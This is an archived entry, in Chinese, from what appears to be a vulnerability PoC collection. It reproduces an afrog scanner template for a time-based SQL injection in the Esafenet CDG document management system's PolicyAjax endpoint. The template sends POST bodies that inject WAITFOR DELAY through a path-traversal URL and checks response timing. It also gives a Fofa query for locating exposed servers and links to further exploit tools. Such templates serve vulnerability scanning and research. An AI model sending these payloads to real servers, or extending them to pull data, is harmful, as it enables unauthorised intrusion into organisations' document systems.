---
title: 'esafenet-cdgserver3-policyajax-sqli: 亿赛通电子文档管理系统-policyajax接口SQL注入'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 亿赛通电子文档管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/esafenet-cdgserver3-policyajax-sqli.yaml
biupoc_url: https://poc.biu.life/ti/w8yogGGeA4WjNOJFMf5ZcSFjYUysy9ADLd_y2euKaMMQYI3HAdgLb6nWNDatLRozG-F0YWkz4YJax3FBZqvgntV3KuG-h5qjLjO1WFbTUv_8_zsDJnGt54y4UQJ06GAs57xc3301WgARaA1ncQ1Iu_L_73w
references:
- https://cn-sec.com/archives/2928774.html
- https://cn-sec.com/archives/2452000.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FNetSecPolicyAjax%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/jjjj1029056414/selfpoc/blob/main/yisaitong-policyajax-sql.py
- https://cloud.tencent.com/developer/article/2441247
- https://github.com/CRlife/YisaiExploitGUI
- https://www.ddpoc.com/DVB-2024-6058.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# esafenet-cdgserver3-policyajax-sqli: 亿赛通电子文档管理系统-policyajax接口SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/w8yogGGeA4WjNOJFMf5ZcSFjYUysy9ADLd_y2euKaMMQYI3HAdgLb6nWNDatLRozG-F0YWkz4YJax3FBZqvgntV3KuG-h5qjLjO1WFbTUv_8_zsDJnGt54y4UQJ06GAs57xc3301WgARaA1ncQ1Iu_L_73w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：亿赛通电子文档管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: app="亿赛通-电子文档安全管理系统"

## PoC

```yaml
id: esafenet-cdgserver3-policyajax-sqli

info:
  name: 亿赛通电子文档管理系统-policyajax接口SQL注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    Fofa: app="亿赛通-电子文档安全管理系统"
  reference:
    - https://mp.weixin.qq.com/s/K2Eaxt8wdj6chzou_OfcrQ
  tags: esafenet,sqli
  created: 2024/02/28

rules:
  r0:
    request:
      method: POST
      path: /CDGServer3/dojojs/../PolicyAjax
      body: command=selectOption&id=-1';WAITFOR DELAY '0:0:10'--&type=JMCL
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r1:
    request:
      method: POST
      path: /CDGServer3/dojojs/../PolicyAjax
      body: command=selectOption&id=-1';WAITFOR DELAY '0:0:6'--&type=JMCL
    expression: response.status == 200 && response.latency <= 8000 &&  response.latency >= 6000
  r2:
    request:
      method: POST
      path: /CDGServer3/dojojs/../PolicyAjax
      body: command=selectOption&id=-1';WAITFOR DELAY '0:0:10'--&type=JMCL
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r3:
    request:
      method: POST
      path: /CDGServer3/dojojs/../PolicyAjax
      body: command=selectOption&id=-1';WAITFOR DELAY '0:0:6'--&type=JMCL
    expression: response.status == 200 && response.latency <= 8000 &&  response.latency >= 6000
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_esafenet-cdgserver3-policyajax-sqli-亿赛通电子文档管理系统-policyajax接口sql注入.yaml`](../../pocs/2025/2025_esafenet-cdgserver3-policyajax-sqli-亿赛通电子文档管理系统-policyajax接口sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/esafenet-cdgserver3-policyajax-sqli.yaml
- https://cn-sec.com/archives/2928774.html
- https://cn-sec.com/archives/2452000.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FNetSecPolicyAjax%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/jjjj1029056414/selfpoc/blob/main/yisaitong-policyajax-sql.py
- https://cloud.tencent.com/developer/article/2441247
- https://github.com/CRlife/YisaiExploitGUI
- https://www.ddpoc.com/DVB-2024-6058.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
